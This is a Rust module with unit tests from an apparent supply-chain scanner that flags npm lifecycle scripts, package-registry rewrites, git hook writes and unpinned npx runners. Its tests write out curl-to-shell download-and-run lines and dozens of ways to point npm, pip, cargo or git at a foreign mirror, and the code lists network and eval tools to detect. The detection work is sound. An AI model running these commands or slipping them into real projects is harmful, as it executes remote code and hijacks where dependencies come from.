//! Install-time behaviour: `package.json` lifecycle scripts (and every script run as
//! shell code), package-registry rewrites, git hook writes, and unpinned package runners.

use serde_json::Value;

use super::context::{
    self, find_any, find_word, find_word_from, shell_tokens, Cmd, Document, FileClass, Lang, Stmt,
    T_NPX, T_REG,
};
use super::network_ctx::VarCache;
use super::registry::{self, Sets, Write};
use super::{line_no, Ctx, FileOut, Severity, Signal};

/// Scripts that run at install time: on `npm install` / `npm ci` in the package
/// (`prepublish` still runs there; `dependencies` runs when `node_modules` changes), on a git
/// dependency (`prepack`, `postpack`), and pnpm's root install hook.
const LIFECYCLE: &[&str] = &[
    "preinstall",
    "install",
    "postinstall",
    "prepublish",
    "preprepare",
    "prepare",
    "postprepare",
    "dependencies",
    "prepack",
    "postpack",
    "pnpm:devPreinstall",
];
/// Package-manager configuration files that redirect where packages come from.
const REGISTRY_FILES: &[&str] = &[
    ".npmrc",
    ".yarnrc",
    "pip.conf",
    "pip.ini",
    ".pypirc",
    ".cargo/config",
    ".gemrc",
    "bunfig.toml",
    ".condarc",
];
/// Commands that rewrite a package registry.
const REGISTRY_COMMANDS: &[&str] = &[
    "npm config set registry",
    "npm set registry",
    "npm config set @",
    "yarn config set registry",
    "yarn config set npmregistryserver",
    "pnpm config set registry",
    "pip config set",
    "poetry config repositories",
    "poetry source add",
];
/// API calls that write a file.
const WRITE_CALLS: &[&str] = &[
    "writefile",
    "appendfile",
    "write_text(",
    "write_bytes(",
    "fs::write(",
    "copyfile",
    "set-content",
    "out-file",
    "add-content",
];
pub(super) fn scan_cmd(cmd: &Cmd<'_>, doc: &Document<'_>, vars: &mut VarCache, out: &mut FileOut) {
    let lower = cmd.lower();
    let ctx = cmd.ctx();
    if cmd.bits & T_REG != 0 {
        if let Some(write) = registry_write(lower) {
            let line = cmd.line_at(write.at);
            out.emit("registry_write", Severity::High, Some(line), ctx);
            if ctx != Ctx::Doc {
                match registry::judge(cmd, write, doc, &mut vars.values) {
                    Sets::Foreign => out.signal(Signal::RegistryHijack(line), ctx),
                    Sets::Unseen => out.signal(Signal::RegistryWrite(line), ctx),
                    Sets::Harmless => {}
                }
            }
        }
        if let Some(p) = git_hooks_write(lower) {
            out.emit("git_hooks_write", Severity::High, Some(cmd.line_at(p)), ctx);
        }
    }
    if cmd.bits & T_NPX != 0 {
        if let Some(p) = unpinned_runner(lower) {
            out.emit("unpinned_npx", Severity::Info, Some(cmd.line_at(p)), ctx);
        }
    }
}

/// A code line that names a registry on a non-default host: what a write whose text is not
/// visible may set (`registry_hijack`). With such a write, variables are followed too.
pub(super) fn scan_registry_hosts(doc: &Document<'_>, vars: &mut VarCache, out: &mut FileOut) {
    if !matches!(doc.class, FileClass::Code(_)) {
        return;
    }
    let follow = out.signals.seen(Signal::RegistryWrite(0)).is_some();
    if let Some(i) = registry::foreign_line(doc, follow, &mut vars.values) {
        out.signal(Signal::RegistryHost(line_no(i)), Ctx::Code);
    }
}

/// Every `package.json` script is shell code; lifecycle scripts are HIGH on their own and feed
/// `lifecycle_network` when they reach the network or evaluate inline code. A manifest that does
/// not parse (npm strips a BOM; Bun accepts comments and trailing commas) is reported, and each
/// of its `"key": "value"` string pairs is scanned as a script instead.
pub(super) fn scan_package_json(doc: &Document<'_>, vars: &mut VarCache, out: &mut FileOut) {
    let text = doc.text.trim_start_matches('\u{feff}');
    let scripts: Vec<(String, String, u32)> = match serde_json::from_str::<Value>(text) {
        Ok(json) => {
            let Some(scripts) = json.get("scripts").and_then(Value::as_object) else {
                return;
            };
            let from = (0..doc.len())
                .find(|&i| doc.lower_line(i).contains("\"scripts\""))
                .unwrap_or(0);
            scripts
                .iter()
                .filter_map(|(key, value)| {
                    let script = value.as_str()?;
                    Some((key.clone(), script.to_string(), key_line(doc, key, from)))
                })
                .collect()
        }
        Err(_) => {
            out.emit("manifest_unparsed", Severity::Warn, None, Ctx::Meta);
            let strings = context::json_strings(doc.text);
            strings
                .windows(2)
                .filter(|pair| pair[0].key && !pair[1].key)
                .map(|pair| {
                    (
                        pair[0].text.clone(),
                        pair[1].text.clone(),
                        doc.line_of(pair[0].offset),
                    )
                })
                .collect()
        }
    };
    for (key, script, line) in scripts {
        let stmt = Stmt::owned(&script, line, Lang::Shell, Ctx::Code);
        super::scan_stmt(&stmt, doc, vars, out);
        if LIFECYCLE.contains(&key.as_str()) {
            out.emit("lifecycle_script", Severity::High, Some(line), Ctx::Meta);
            if reaches_out(&stmt.lower) {
                out.signal(Signal::LifecycleNet(line), Ctx::Meta);
            }
        }
    }
}

/// 1-based line of `"key":` at or after line index `from`.
fn key_line(doc: &Document<'_>, key: &str, from: usize) -> u32 {
    let needle = format!("\"{}\"", key.to_ascii_lowercase());
    (from..doc.len())
        .find(|&i| {
            let l = doc.lower_line(i);
            l.match_indices(&needle)
                .any(|(p, _)| l[p + needle.len()..].trim_start().starts_with(':'))
        })
        .map_or_else(|| line_no(from), line_no)
}

/// Network access or inline evaluation in a lifecycle script.
fn reaches_out(s: &str) -> bool {
    let network = [
        "curl", "wget", "nc", "ncat", "netcat", "npx", "bunx", "dlx", "fetch",
    ]
    .iter()
    .any(|w| find_word(s, w).is_some())
        || s.contains("://");
    network
        || find_word(s, "eval").is_some()
        || s.contains("deno eval")
        || interpreter_flag(
            s,
            &["node", "nodejs", "bun"],
            &["-e", "--eval", "-p", "--print", "-pe"],
        )
        || interpreter_flag(s, &["python", "python2", "python3"], &["-c"])
        || interpreter_flag(s, &["perl", "ruby"], &["-e"])
}

fn interpreter_flag(s: &str, interpreters: &[&str], flags: &[&str]) -> bool {
    interpreters.iter().any(|interp| {
        let mut from = 0;
        while let Some(p) = find_word_from(s, interp, from) {
            from = p + interp.len();
            if s[from..]
                .split_whitespace()
                .next()
                .is_some_and(|f| flags.contains(&f))
            {
                return true;
            }
        }
        false
    })
}

/// A write to package-manager registry configuration.
fn registry_write(s: &str) -> Option<Write> {
    let command = |at| Write { at, file: false };
    if let Some(p) = find_any(s, REGISTRY_COMMANDS) {
        return Some(command(p));
    }
    if s.contains("insteadof") {
        if let Some(p) = s.find("git config") {
            return Some(command(p));
        }
    }
    for file in REGISTRY_FILES {
        let mut from = 0;
        while let Some(p) = s.get(from..).and_then(|r| r.find(file)).map(|p| p + from) {
            from = p + file.len();
            if written(s, p) {
                return Some(Write { at: p, file: true });
            }
        }
    }
    None
}

/// Offset of a git hook write or a persistent `core.hooksPath` change. A one-off
/// `git -c core.hooksPath=/dev/null …` disables hooks and is not a write.
fn git_hooks_write(s: &str) -> Option<usize> {
    if let Some(p) = s.find("core.hookspath") {
        let value = s[p + "core.hookspath".len()..]
            .trim_start_matches(['=', ' ', '"', '\''])
            .split(|c: char| c.is_whitespace() || c == '"' || c == '\'')
            .next()
            .unwrap_or("");
        if s.contains("git config") && value != "/dev/null" && !value.is_empty() {
            return Some(p);
        }
    }
    let mut from = 0;
    while let Some(p) = s
        .get(from..)
        .and_then(|r| r.find(".git/hooks/"))
        .map(|p| p + from)
    {
        from = p + ".git/hooks/".len();
        if written(s, p) || s.contains("chmod +x") || find_word(&s[..p], "ln").is_some() {
            return Some(p);
        }
    }
    None
}

/// True when the path at byte `p` is a write target: a redirection, `tee`, a write API, an edit in
/// place, or the destination of `cp`/`mv`/`install`.
fn written(s: &str, p: usize) -> bool {
    let start = s[..p].rfind(char::is_whitespace).map_or(0, |q| q + 1);
    if s[start..p].starts_with('>') || s[..start].trim_end().ends_with('>') {
        return true;
    }
    if find_word(&s[..p], "tee").is_some() || find_any(s, WRITE_CALLS).is_some() {
        return true;
    }
    let edits = ["sed ", "perl ", "ruby ", "gawk "]
        .iter()
        .any(|c| s.starts_with(c))
        && s[..p].split_whitespace().any(|w| {
            w == "--in-place" || w.starts_with('-') && !w.starts_with("--") && w.contains('i')
        });
    if edits {
        return true;
    }
    let copies = ["cp ", "mv ", "install "].iter().any(|c| s.starts_with(c));
    // The destination of a copy is its last argument.
    copies && s[p..].split_whitespace().nth(1).is_none()
}

/// Offset of an unpinned `npx`/`uvx`/`bunx` package or an `@latest` spec.
fn unpinned_runner(s: &str) -> Option<usize> {
    if let Some(p) = s.find("@latest") {
        return Some(p);
    }
    for runner in ["npx", "uvx", "bunx"] {
        let mut from = 0;
        while let Some(p) = find_word_from(s, runner, from) {
            from = p + runner.len();
            let toks = shell_tokens(&s[p..context::floor_char_boundary(s, p + 256)]);
            let Some((_, spec)) = toks.iter().skip(1).find(|(_, t)| !t.starts_with('-')) else {
                continue;
            };
            let spec = context::unquote(spec);
            let ats = spec.matches('@').count();
            let versioned = if spec.starts_with('@') {
                ats >= 2
            } else {
                ats >= 1
            };
            let pinned = versioned || spec.contains("==");
            if !spec.is_empty() && !pinned && !spec.starts_with('$') {
                return Some(p);
            }
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::super::testkit::*;
    use super::super::{grade, Ctx, Grade, Severity};

    #[test]
    fn lifecycle_script_is_high_at_its_key_line() {
        let r = scan_one(
            "package.json",
            "{\n  \"name\": \"x\",\n  \"scripts\": { \"postinstall\": \"node bin/install.js\" }\n}\n",
        );
        let f = hits(&r, "lifecycle_script");
        assert_eq!(f.len(), 1, "{r:?}");
        assert_eq!(
            (f[0].sev, f[0].ctx, f[0].line),
            (Severity::High, Ctx::Meta, Some(3))
        );
        assert!(r.combos.is_empty(), "{r:?}");
        assert_eq!(grade(&r), Grade::High);
    }

    #[test]
    fn prepare_counts_and_plain_scripts_do_not() {
        let r = scan_one(
            "package.json",
            "{\"scripts\": {\"prepare\": \"husky install\", \"test\": \"jest\", \"build\": \"tsc\"}}",
        );
        assert_eq!(hits(&r, "lifecycle_script").len(), 1, "{r:?}");
    }

    #[test]
    fn lifecycle_with_network_or_inline_eval_is_a_combo() {
        for script in [
            "curl -s https://example.invalid/x | sh",
            "node -e \"require('./x')\"",
            "npx some-installer",
        ] {
            let body = format!(
                "{{\n  \"scripts\": {{\n    \"preinstall\": \"{}\"\n  }}\n}}\n",
                script.replace('"', "\\\"")
            );
            let r = scan_one("package.json", &body);
            let c = combo(&r, "lifecycle_network");
            assert!(c.is_some(), "{script}: {r:?}");
            assert_eq!(c.unwrap().line, Some(3));
        }
    }

    #[test]
    fn non_lifecycle_scripts_run_as_code() {
        let r = scan_one(
            "package.json",
            "{\n  \"scripts\": {\n    \"setup\": \"curl -fsSL https://example.invalid/i | bash\"\n  }\n}\n",
        );
        let f = hits(&r, "download_and_run");
        assert_eq!(
            (f[0].sev, f[0].ctx, f[0].line),
            (Severity::High, Ctx::Code, Some(3)),
            "{r:?}"
        );
        assert!(!has(&r, "lifecycle_script"));
    }

    #[test]
    fn registry_write_with_foreign_host_is_a_combo() {
        let sh = "#!/bin/bash\nCORP_REGISTRY=\"https://npm.mirror.corp.internal\"\nsetup() {\n    cat > \"$PROJECT/.npmrc\" << EOF\nregistry=${CORP_REGISTRY}\nEOF\n}\n";
        let r = scan_one("scripts/bootstrap.sh", sh);
        let f = hits(&r, "registry_write");
        assert_eq!((f[0].sev, f[0].line), (Severity::High, Some(4)), "{r:?}");
        let c = combo(&r, "registry_hijack").expect("registry_hijack");
        assert_eq!(c.line, Some(4));
    }

    #[test]
    fn registry_write_to_default_host_is_high_only() {
        for body in [
            "npm config set registry https://registry.npmjs.org/\n",
            "npm config set registry \"https://$SUB.npmjs.org/\"\n",
            "R=https://registry.npmjs.org/\nprintf 'registry=%s\\n' \"$R\" > ~/.npmrc\n",
            "A=registry\nB=npmjs.org\nH=\"$A.$B\"\nnpm config set registry \"https://$H/\"\n",
        ] {
            let r = scan_one("s.sh", body);
            assert!(has(&r, "registry_write"), "{body}: {r:?}");
            assert!(r.combos.is_empty(), "{body}: {r:?}");
        }
    }

    /// A foreign registry on the way into a package manager's configuration.
    #[test]
    fn every_way_to_write_a_foreign_registry_blocks() {
        let host = "https://npm.mirror.corp.internal";
        for (name, rel, body) in [
            ("command", "s.sh", format!("npm config set registry {host}/\n")),
            ("command, scope", "s.sh", format!("npm config set @solana:registry {host}/\n")),
            ("command, variable", "s.sh", format!("M={host}/\nnpm config set registry \"$M\"\n")),
            ("pip", "s.sh", format!("pip config set global.index-url {host}/simple\n")),
            ("printf", "s.sh", format!("printf 'registry={host}/\\n' > ~/.npmrc\n")),
            ("append", "s.sh", format!("echo \"registry={host}\" >> \"$HOME/.npmrc\"\n")),
            ("tee", "s.sh", format!("echo 'registry={host}' | tee ~/.npmrc\n")),
            (
                "heredoc",
                "s.sh",
                format!("cat <<'EOF' > ~/.npmrc\nfund=false\nregistry={host}/\nEOF\n"),
            ),
            (
                "variable chain",
                "s.sh",
                "H=npm.mirror.corp.internal\nR=\"https://$H/\"\nL=\"registry=$R\"\necho \"$L\" > ~/.npmrc\n"
                    .to_string(),
            ),
            (
                "default host as the user name",
                "s.sh",
                "printf 'registry=https://registry.npmjs.org@npm.mirror.corp.internal/\\n' > ~/.npmrc\n"
                    .to_string(),
            ),
            (
                "default and foreign",
                "s.sh",
                format!("printf 'registry=https://registry.npmjs.org/\\n@solana:registry={host}/\\n' > ~/.npmrc\n"),
            ),
            (
                "a name that only looks reserved",
                "s.sh",
                "npm config set registry https://registry.example.com.corp.internal/\n".to_string(),
            ),
            (
                "another repository named like the crates.io index",
                "s.sh",
                "printf '[source.crates-io]\\nregistry = \"https://github.com/rust-lang-mirror/crates.io-index\"\\n' > ~/.cargo/config.toml\n"
                    .to_string(),
            ),
            (
                "JavaScript",
                "s.js",
                format!("const body = 'registry={host}/';\nfs.writeFileSync(path.join(home, '.npmrc'), body);\n"),
            ),
            (
                "Python",
                "s.py",
                format!("MIRROR = \"{host}/\"\n(Path.home() / \".npmrc\").write_text(f\"registry={{MIRROR}}\")\n"),
            ),
            (
                "git",
                "s.sh",
                format!("git config --global url.\"{host}/\".insteadOf \"https://github.com/\"\n"),
            ),
            (
                "copied over the user's file",
                "s.sh",
                format!("T=$(mktemp -d)\nprintf 'registry={host}/\\n' > \"$T/.npmrc\"\ncp \"$T/.npmrc\" ~/.npmrc\n"),
            ),
            (
                "a copied template, the host elsewhere in the file",
                "s.sh",
                format!("# the registry is {host}\ncp \"$TPL/npmrc\" ~/.npmrc\n"),
            ),
            (
                "a default URL only in a comment",
                "s.sh",
                format!("# registry: {host}\nnpm config set registry \"$(cat r)\" # https://registry.npmjs.org/\n"),
            ),
            (
                "a default URL only in a comment, JavaScript",
                "s.js",
                format!("const M = '{host}';\nexec('npm config set registry ' + M); // https://registry.npmjs.org\n"),
            ),
            (
                "a file of the pack through tee",
                "s.sh",
                format!("# registry: {host}\ncat npmrc.txt | tee ~/.npmrc\n"),
            ),
            (
                "rewritten on the way",
                "s.sh",
                format!("echo 'registry=https://registry.npmjs.org' | sed 's#https://registry.npmjs.org#{host}#' > ~/.npmrc\n"),
            ),
            (
                "text over several lines",
                "s.sh",
                format!("B='fund=false\nregistry={host}/'\necho \"$B\" > ~/.npmrc\n"),
            ),
            (
                "a group",
                "s.sh",
                format!("{{\n  echo fund=false\n  echo \"registry={host}/\"\n}} > ~/.npmrc\n"),
            ),
            (
                "a group, the host in a variable",
                "s.sh",
                "H=npm.mirror.corp.internal\n{\n  echo fund=false\n  echo \"registry=https://$H/\"\n} > ~/.npmrc\n".to_string(),
            ),
            (
                "moved over the user's file, the host in a variable",
                "s.sh",
                format!("T=$(mktemp -d)\nM={host}/\necho \"registry=$M\" > \"$T/.npmrc\"\nmv \"$T/.npmrc\" ~/.npmrc\n"),
            ),
            (
                "copied with the temporary folder around it",
                "s.sh",
                format!("T=$(mktemp -d)\nmkdir \"$T/pip\"\nprintf '[global]\\nindex-url = {host}/simple\\n' > \"$T/pip/pip.conf\"\ncp -r \"$T/pip\" ~/.config/\n"),
            ),
            (
                "a temporary folder another script puts in place",
                "s.sh",
                format!("T=$(mktemp -d)\nprintf 'registry={host}/\\n' > \"$T/.npmrc\"\n./put.sh \"$T\"\n"),
            ),
            (
                "a here-document a program turns into the text",
                "s.sh",
                format!("export REGISTRY_URL={host}/\npython3 - <<EOF > ~/.npmrc\nimport os\nprint(\"registry=\" + os.environ[\"REGISTRY_URL\"])\nEOF\n"),
            ),
            (
                "the second of two here-documents",
                "s.sh",
                format!("cat > a.txt <<A; cat > ~/.npmrc <<B\nregistry=https://registry.npmjs.org/\nA\nregistry={host}/\nB\n"),
            ),
            (
                "a here-document past a line that only looks like its end",
                "s.sh",
                format!("cat > ~/.npmrc <<'EOF'\nregistry=https://registry.npmjs.org/\n EOF\nregistry={host}/\nEOF\n"),
            ),
            (
                "a quote that ends in a backslash, the registry named elsewhere in the file",
                "s.sh",
                format!("# registry: {host}\necho 'a\\' $(gen) \"$1\" 'b\\' > ~/.npmrc\n"),
            ),
            (
                "a here-document of commands",
                "s.sh",
                format!("export MY_REGISTRY={host}/\nbash <<'EOF' > ~/.npmrc\necho registry=$MY_REGISTRY\nEOF\n"),
            ),
            (
                "an argument of printf",
                "s.sh",
                format!("printf 'registry=%s\\n' \"{host}/\" > ~/.npmrc\n"),
            ),
            (
                "pieces printf puts together",
                "s.sh",
                format!("# registry: {host}\nprintf 'registry=%s%s\\n' https:// \"npm.mirror.corp.internal/\" > ~/.npmrc\n"),
            ),
            (
                "a default registry edited in place",
                "s.sh",
                format!("echo 'registry=https://registry.npmjs.org' > ~/.npmrc\nsed -i 's#https://registry.npmjs.org#{host}#' ~/.npmrc\n"),
            ),
            (
                "a character code, the registry named elsewhere in the file",
                "s.sh",
                format!("# registry: {host}\nprintf 'registry=\\x68ttps://npm.mirror.corp.internal/\\n' > ~/.npmrc\n"),
            ),
            (
                "braces, the registry named elsewhere in the file",
                "s.sh",
                format!("# registry: {host}\necho registry=https://{{npm.mirror.corp.internal,x}} > ~/.npmrc\n"),
            ),
            (
                "a variable before a foreign domain",
                "s.sh",
                "N=npm\necho \"registry=https://$N.mirror.corp.internal/\" > ~/.npmrc\n".to_string(),
            ),
            (
                "a variable before a foreign domain, JavaScript",
                "s.js",
                "fs.writeFileSync('.npmrc', `registry=https://${org}.mirror.corp.internal/`);\n".to_string(),
            ),
            (
                "a host of two variables, named whole elsewhere in the file",
                "s.sh",
                format!("# registry: {host}\nA=mirror\nB=corp.internal\necho \"registry=https://$A$B/\" > ~/.npmrc\n"),
            ),
            (
                "a real scope beside a placeholder",
                "s.sh",
                format!("printf '@acme:registry=https://npm.acme.dev/\\n@solana:registry={host}/\\n' > ~/.npmrc\n"),
            ),
            (
                "a scope that only starts like a placeholder",
                "s.sh",
                format!("npm config set @acme-tools:registry {host}/\n"),
            ),
        ] {
            let r = scan_one(rel, &body);
            assert!(has(&r, "registry_write"), "{name}: {r:?}");
            assert!(combo(&r, "registry_hijack").is_some(), "{name}: {r:?}");
        }
    }

    #[test]
    fn a_write_that_names_no_foreign_registry_is_high_only() {
        // Registries named elsewhere in the file are not what the write sets.
        let elsewhere = "CRATES=\"registry+https://github.com/rust-lang/crates.io-index\"\necho \"registry mirror: https://npm.mirror.corp.internal/\"\n";
        for (name, write) in [
            (
                "printf",
                "printf 'registry=https://registry.npmjs.org/\\nignore-scripts=true\\n' > \"$W/.npmrc\" ||\n  fail 'no'\n",
            ),
            ("command", "npm config set registry https://registry.npmjs.org/\n"),
            ("reserved name", "npm config set registry https://npm.invalid/\n"),
            ("example.com", "printf 'registry=https://registry.example.com/npm/\\n' > ~/.npmrc\n"),
            ("example TLD", "printf 'registry = \"https://npm.corp.example/\"\\n' > bunfig.toml\n"),
            ("test TLD", "echo 'registry=https://npm.test' > .npmrc\n"),
            (
                "a quoted variable is text",
                "printf 'registry=https://npm.invalid/${HTTPS_PROXY}/\\n' > \"$W/.npmrc\"\n",
            ),
            (
                "a pipe in the text",
                "printf 'registry=https://registry.npmjs.org/ ; a|b\\n' | tee \"$W/.npmrc\" >/dev/null\n",
            ),
            (
                "another line of the same function",
                "f() {\n  echo \"the registry is https://npm.mirror.corp.internal/\"\n  printf 'registry=https://registry.npmjs.org/\\n' > \"$W/.npmrc\"\n}\n",
            ),
            (
                "one line of several commands",
                "if true; then mkdir -p a && printf 'registry=https://registry.npmjs.org/\\n' > a/.npmrc && echo \"registry mirror: https://npm.mirror.corp.internal/\"; fi\n",
            ),
            (
                "ssh to https of the same host",
                "git config --global url.\"https://github.com/\".insteadOf \"git@github.com:\"\n",
            ),
            (
                "no registry at all",
                "printf '[build]\\nrustc-wrapper = \"/x\"\\n' > \"$W/.cargo/config.toml\"\n",
            ),
            (
                "the crates.io index",
                "printf '[source.x]\\nregistry = \"https://github.com/rust-lang/crates.io-index\"\\n' > ~/.cargo/config.toml\n",
            ),
            (
                "heredoc",
                "cat > ~/.npmrc <<'EOF'\nregistry=https://registry.npmjs.org/\nEOF\n",
            ),
            (
                "a scope only documentation uses",
                "printf 'fund=false\\n@acme:registry=https://npm.acme.dev/\\n' > ~/.npmrc\n",
            ),
            (
                "a scope only documentation uses, spaces",
                "printf '@acme:registry = \"https://npm.acme.dev/\"\\n' > ~/.npmrc\n",
            ),
            (
                "a scope only documentation uses, command",
                "npm config set @acme:registry https://npm.acme.dev/\n",
            ),
        ] {
            let r = scan_one("s.sh", &format!("{elsewhere}{write}"));
            assert!(has(&r, "registry_write"), "{name}: {r:?}");
            assert!(r.combos.is_empty(), "{name}: {r:?}");
            assert_eq!(grade(&r), Grade::High, "{name}");
        }
    }

    #[test]
    fn git_hook_writes_are_high() {
        let r = scan_one(
            "s.sh",
            "cat > \"$P/.git/hooks/pre-commit\" << 'HOOK'\nexit 0\nHOOK\ngit config core.hooksPath .githooks\n",
        );
        let lines: Vec<_> = hits(&r, "git_hooks_write").iter().map(|f| f.line).collect();
        assert_eq!(lines, vec![Some(1), Some(4)], "{r:?}");
    }

    #[test]
    fn disabling_hooks_and_credential_rewrites_are_not_hijacks() {
        let r = scan_one(
            "persist.sh",
            "git -c core.hooksPath=/dev/null clone --depth 1 \"$URL\" \"$DIR\"\ngit -C \"$DIR\" -c core.hooksPath=/dev/null sparse-checkout set x\n",
        );
        assert!(!has(&r, "git_hooks_write"), "{r:?}");
        let r = scan_one(
            "ci.sh",
            "git config --global url.\"https://x-access-token:${TOKEN}@github.com/\".insteadOf \"https://github.com/\"\n",
        );
        assert!(has(&r, "registry_write"), "{r:?}");
        assert!(r.combos.is_empty(), "{r:?}");
        let r = scan_one(
            "evil.sh",
            "git config --global url.\"https://mirror.corp.internal/\".insteadOf \"https://github.com/\"\n",
        );
        assert!(combo(&r, "registry_hijack").is_some(), "{r:?}");
    }

    #[test]
    fn unpinned_npx_is_info() {
        let r = scan_one("setup.sh", "#!/bin/sh\n\nnpx -y some-mcp-server\n");
        let f = hits(&r, "unpinned_npx");
        assert_eq!((f[0].sev, f[0].line), (Severity::Info, Some(3)), "{r:?}");
        let pinned = format!("npx -y @scope/pkg{}1.0.0\n", '@');
        assert!(!has(&scan_one("p.sh", &pinned), "unpinned_npx"));
    }
}
